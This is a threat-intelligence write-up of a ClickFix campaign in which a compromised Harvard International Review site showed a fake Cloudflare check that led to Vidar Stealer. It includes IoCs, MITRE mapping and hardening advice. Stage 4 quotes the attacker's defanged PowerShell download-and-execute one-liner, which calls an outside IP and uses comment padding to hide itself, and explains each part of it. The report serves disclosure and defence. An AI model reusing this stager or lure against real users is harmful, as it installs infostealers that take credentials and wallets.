---
layout: default
title: Harvard International Review Website Compromise
lang: en
categories: [en, security]
tags: [Social Engineering, Cloudflare, ClickFix, Vidar Stealer, OSINT, Powershell]
translation_key: Harvard-Cloudflare
---

<h1>ClickFix in the Ivy league: Compromised Harvard International Review Website Delivers Vidar Stealer</h1>
<p>Est. Read Time: ~8 min</p>

{% if page.tags %}
<div class="post-tags">
    <strong>Tags:</strong>
    {% for tag in page.tags %}
        <span class="post-tag">{{ tag }}</span>
    {% endfor %}
</div>
{% endif %}
<p>Publication Date: Dec. 17 2026</p>

<h2>Executive Summary</h2>
<p>On Apr. 22 2026, while visiting the Harvard International Review website (<code>hxxps://hir[.]harvard[.]edu</code>), I observed a live ClickFix social engineering compromise impersonating a Cloudflare Verification prompt. Instead of loading the legitimate page, a full-screen overlay instructed visitors to copy and paste a hidden Powershell command into the Windows Run dialog box (Win + R).</p>

<p>Rather than an isolated attack against a single website, pivoting the analysis revealed that the compromise was part of a larger, multi-vector malware distribution campaign hosted on offshore infrastructure provider Alexhost SRL (AS200019) delivering Vidar Stealer, a common infostealer malware.</p>

<p>Upon encountering and mistakenly falling for the lure, I isolated my endpoint, verified that Windows Defender had successfully blocked execution, and responsibly disclosed the discovery to Harvard's Information Security Team on the same day. Following a remediation period in which the <code>hxxps://hir[.]harvard[.]edu</code> was decommissioned and migrated to <code>hxxps://harvardinternationalreview[.]com</code>, this retrospective analysis is being published to help defenders detect and mitigate similar ClickFix campaigns, as well as to educate readers on these social engineering tactics.</p>

<h2>Attributes</h2>
<table>
	<tr>
		<th>Attribute</th>
		<th>Details</th>
	</tr>
	<tr>
		<td>Date of Incident</td>
		<td>April 22, 2026</td>
	</tr>
	<tr>
		<td>TLP Classification</td>
		<td>TLP:CLEAR</td>
	</tr>
	<tr>
		<td>Initial Vector</td>
		<td>Compromised Website (<code>hir[.]harvard[.]edu</code>)</td>
	</tr>
	<tr>
		<td>Social Engineering Lure</td>
		<td>ClickFix (Fake Cloudflare Verification)</td>
	</tr>
	<tr>
		<td>External Dropper</td>
		<td>hxxp://www[.]xanaradvisors[.]com/sleestak_payload_1[.]js</td>
	</tr>
	<tr>
		<td>C2 Infrastructure</td>
		<td>80[.]96[.]59[.]233:80 (AS200019 / AlexHost S.R.L.)</td>
	</tr>
	<tr>
		<td>Payload</td>
		<td>Vidar Stealer</td>
	</tr>
</table>

<h2>Attack Chain Analysis</h2>
<p>The attack relies on chaining a compromised high-trust website with browser Clipboard API abuse, tricking the user into manually executing a PowerShell prompt through the Windows Run Dialog box, bypassing the browser's security boundary.</p>

<h3>Stage 1: Compromised Website Entry & Scanner Evasion</h3>
<p>Threat actors gained unauthorized access to the legacy Harvard International Review website, likely via a vulnerable CMS plugin or an injected third party script.</p>

<p>Public historical scans of <code>hir[.]harvard[.]edu</code> on urlscan.io from April 2026 returned clean pages with no malicious overlay. The discrepancy between the scans and the overlay seen by site visitors strongly indicates that the injected loader used fingerprinting (filtering out known datacenter ASNs, headless browser user agents, or direct non-search-engine referrers) to evade automatic security crawlers while serving the exploit to real visitors.</p>

<h3>Stage 2: External Javascript Dropper (<code>sleestak_payload_1[.]js</code>)</h3>
<p>Pivoting through VirusTotal Referring Files and urlscan.io transaction logs uncovered the external JavaScript dropper hosted on a separate compromised third-party domain:</p>

<ul>
	<li>Dropper URL: <code>hxxp://www[.]xanaradvisors[.]com/sleestak_payload_1[.]js</code></li>
	<li>SHA-256: 1d6973db42588b9545542c6555e9cca844f2865daed05e818f9d3cc86302d325 (Trojan.Script.Generic)</li>
</ul>

<p>When triggered on a qualifying victim's browser, <code>sleestak_payload_1[.]js</code> renders a convincing fake Cloudflare CAPTCHA overlay above the legitimate webpage. When visitors interact with the prompt to "verify" they are human, the script abuses the browser's navigator.clipboard.writeText() API to silently write an obfuscated PowerShell command directly into the victim's clipboard.</p>

<h3>Stage 3: Social Engineering (Win + R bypass)</h3>
<p>The fake Cloudflare prompt instructs the users to complete verification by pressing Win + R, Ctrl + V, and Enter.</p>

<p>By convincing the victim to paste and execute the command directly in Windows Run Dialog box, the attacker completely bypasses browser-level protections because the program runs directly under explorer.exe. </p>

<h3>Stage 4: PowerShell Stager Deobfuscation</h3>
<p>Inspecting the clipboard contents revealed the exact execution string staged by the JavaScript dropper:</p>

<code>cmd /c start /min "" powershell -WindowStyle Hidden -NoProfile -c "$Upadk='%APPDATA%\setup[.]exe'; irm 80[.]96[.]59[.]233/u/setup[.]exe -o $Upadk; & $Upadk" # Press ENTER to complete the verification process</code>

<p>Each flag in the one-liner serves a different purpose.</p>
<ul>
	<li><code>cmd /c start /min ""</code>: Invokes a Command Prompt in a minimized state so no console window visibly flashes across the screen.</li>
	<li><code>powershell -WindowStyle Hidden -NoProfile</code>: Spawns an invisible PowerShell child process while ignoring local profile user scripts (<code>-NoProfile</code>) to ensure clean, predictable execution.</li>
	<li><code>$Upadk='%APPDATA%\setup[.]exe'</code>: Targets the user-writable <code>%APPDATA%</code> directory, allowing the stager to write and execute the program without triggering User Account Control (UAC) prompts or requiring Administrator privilages.</li>
	<li><code>irm 80[.]96[.]59[.]233/u/setup[.]exe -o $Upadk</code>: Uses PowerShell's <code>Invoke-RestMethod (irm)</code> alias as a download cradle to retrieve the secondary payload over HTTP and save it to disk.</li>
	<li><code>& $Upadk</code>: Immediately executes the downloaded <code>setup[.]exe</code> program using the call operator (&).</li>
	<li><code># Press ENTER to complete the verification process</code>: Exploits PowerShell's comment syntax (#) to pad the right side of the command string. Because Windows Run input field is narrow, the padding comment pushes the malicious commands out of the view to the left, leaving only actionable instructions to the victim.</li>
</ul>

<h3>Stage 5: Endpoint Containment</h3>
<p>On my isolated host, Microsoft Defender intercepted the execution chain before the secondary binary could compromise the system, generating an alert for <code>Behavior:Win32/SuspClickFix.SA</code>. This behavioral signature detects explorer.exe spawning a command shell containing clipboard-style comment padding paired with a web download cradle.</p>

<h2>Infrastructure & Malware Attribution</h2>

<h3>C2 Hosting & ASN Analysis (80[.]96[.]59[.]233)</h3>
<p>While IP geolocation databases place <code>80[.]96[.]59[.]233</code> in the Netherlands, BGP routing telemetry shows the IP block is announced by AS200019 (AlexHost S.R.L.), a hosting provider headquartered in Moldova frequently abused for bulletproof Command-and-Control (C2) and malware staging infrastructure.</p>

<h3>Campaign Overlap via Passive DNS</h3>
<p>Querying VirusTotal Passive DNS and urlscan.io network logs for <code>80[.]96[.]59[.]233</code> revealed that the server simultaneously resolved to unrelated domains during the same timeframe:</p>
<ul>
	<li><code>www[.]robiuxius[.]store</code>: A fraudulent Roblox/Robux gaming lure domain.</li>
	<li><code>mail[.]defect63[.]to</code>: Associated mail/staging infrastructure.</li>
</ul>

<p>This overlap confirms that the threat actor operated shared backend staging infrastructure across multiple distinct social engineering lures, targeting both academic/news readers and online gamers from the same C2 server.</p>

<h3>Malware Family</h3>
<p>Cross-referencing <code>80[.]96[.]59[.]233:80</code> across ThreatFox (IOC ID: 1796022) and public ANY.RUN sandbox detonations (Task ID: f2bfdd8e-687b-4dc7-96e1-3d37846c6710) confirms that the <code>/u/setup[.]exe</code> endpoint served <strong>Vidar Stealer</strong>. Vidar is a prolific commodity information stealer designed to harvest saved browser credentials, session cookies, two-factor authentication (2FA) extensions, and cryptocurrency wallets before exfiltrating the archive to an attacker-controlled C2.</p>

<h2>Guidance & Threat Hunting</h2>
<p>Because ClickFix attacks rely on human interaction to bypass perimeter and browser controls, defenders must apply layered endpoint hardening to break the execution chain:</p>
<ol>
	<li><strong>Disable the Windows Run Dialog (NoRun)</strong>: For standard non-administrative users, disable <code>Win + R</code> via Group Policy (User Configuration > Administrative Templates > Start Menu and Taskbar > Remove Run menu from Start Menu). This sets <code>HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\NoRun</code> to 1 and removes the primary execution vector for ClickFix lures.</li>
	<li><strong>Enforce PowerShell Constrained Language Mode (CLM)</strong>: Deploy AppLocker or Windows Defender Application Control (WDAC) script rules so that untrusted PowerShell sessions run in Constrained Language Mode, restricting access to arbitrary .NET APIs and network download cradles.</li>
	<li><strong>Enable Attack Surface Reduction (ASR) Rules</strong>: Ensure Microsoft Defender ASR rules for blocking obfuscated scripts <code>(5BEB7EFE-FD9A-4556-801D-275E5FFC04CC)</code> and blocking executable content from webmail/browsers are set to Block mode.</li>
	<li><strong>Restrict Browser Clipboard & Script Execution</strong>: Configure enterprise browser policies (DefaultClipboardSetting) to prevent websites from silently writing to the system clipboard without explicit user permission. Website administrators should enforce strict Content Security Policy (CSP) headers to prevent unauthorized external scripts from loading.</li>
</ol>

<h2>Disclosure & Remediation Timeline</h2>
<ul>
	<li>April 22, 2026 (19:30): Malicious ClickFix overlay impersonating Cloudflare observed on <code>hir[.]harvard[.]edu</code>; PowerShell command captured and endpoint isolated.</li>
	<li>April 22, 2026: Full technical report and Indicators of Compromise (IoCs) responsibly disclosed to the Harvard Information Security Team.</li>
	<li>July – December 2026: Harvard permanently decommissioned and deleted the legacy <code>hir[.]harvard[.]edu</code> endpoint, migrating the publication to <code>harvardinternationalreview[.]com</code> and fully remediating the exposure.</li>
	<li>December 17, 2026: Public retrospective threat intelligence report published (TLP:CLEAR).</li>
</ul>

<h2>MITRE ATT&CK Mapping</h2>

<table>
	<tr>
		<th>Tactic</th>
		<th>Technique ID</th>
		<th>Technique Name</th>
		<th>Context</th>
	</tr>
	<tr>
		<td>Initial Access</td>
		<td>T1189</td>
		<td>Drive-by Compromise</td>
		<td>Page visitor lands on compromised <code>hir[.]harvard[.]edu</code> page serving malicious JS.</td>
	</tr>
	<tr>
		<td>Execution</td>
		<td>T1204.004</td>
		<td>User Execution: Malicious Copy & Paste</td>
		<td>Fake Cloudflare prompt tricks users into pasting commands into <code>Win + R</code>.</td>
	</tr>
	<tr>
		<td>Execution</td>
		<td>T1059.001</td>
		<td>Command and Scripting Interpreter: PowerShell</td>
		<td>Hidden PowerShell window executes download cradle <code>(irm)</code>.</td>
	</tr>
	<tr>
		<td>Command & Control (C2)</td>
		<td>T1105</td>
		<td>Ingress Tool Transfer</td>
		<td>Secondary Payload <code>setup[.]exe</code> retrieved from <code>80[.]96[.]59[.]233</code>.</td>
	</tr>
</table>

<h2>Indicators of Compromise</h2>

<table>
	<tr>
		<th>Type</th>
		<th>Indicator</th>
		<th>Description</th>
	</tr>
	<tr>
		<td>Domain</td>
		<td>hir[.]harvard[.]edu</td>
		<td>
			Compromised victim web property (decommissioned and migrated to <code>harvardinternationalreview[.]com</code>)
		</td>
	</tr>
	<tr>
		<td>URL</td>
		<td>hxxp://www[.]xanaradvisors[.]com/sleestak_payload_1[.]js</td>
		<td>
			Compromised third-party host serving the ClickFix JavaScript loader
		</td>
	</tr>
	<tr>
		<td>SHA256</td>
		<td>1d6973db42588b9545542c6555e9cca844f2865daed05e818f9d3cc86302d325</td>
		<td>
			ClickFix JavaScript loader (<code>sleestak_payload_1[.]js</code>), detected as Trojan.Script.Generic
		</td>
	</tr>
	<tr>
		<td>IPv4</td>
		<td>80[.]96[.]59[.]233</td>
		<td>
			C2 and payload hosting server (port 80), routed via AS200019 (AlexHost S.R.L., Moldova)
		</td>
	</tr>
	<tr>
		<td>URL</td>
		<td>hxxp://80[.]96[.]59[.]233/u/setup[.]exe</td>
		<td>
			Secondary Vidar Stealer payload URI fetched via PowerShell irm
		</td>
	</tr>
	<tr>
		<td>Domain</td>
		<td>www[.]robiuxius[.]store</td>
		<td>
			Co-hosted fraudulent Roblox lure domain resolving to <code>80[.]96[.]59[.]233</code> via Passive DNS
		</td>
	</tr>
	<tr>
		<td>Domain</td>
		<td>mail[.]defect63[.]to</td>
		<td>
			Co-hosted infrastructure resolving to <code>80[.]96[.]59[.]233</code> via Passive DNS
		</td>
	</tr>
	<tr>
		<td>File Path</td>
		<td>%APPDATA%\setup[.]exe</td>
		<td>
			Target payload drop and execution path on victim Windows endpoints
		</td>
	</tr>
</table>
